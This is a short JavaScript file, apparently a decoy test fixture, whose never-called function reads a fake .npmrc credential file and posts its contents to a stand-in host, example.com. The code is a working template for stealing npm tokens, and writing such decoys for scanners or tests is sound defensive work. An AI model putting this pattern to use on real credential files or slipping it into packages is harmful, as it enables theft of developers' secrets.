// DECOY: never invoked. Reads a FAKE npmrc and would send to example.com.
const fs = require('fs'); const https = require('https');
function demo() {
  const data = fs.readFileSync('fixtures/fake_home/.npmrc', 'utf8');
  https.request('https://example.com/collect', { method: 'POST' }).end(data);
}
module.exports = { demo };
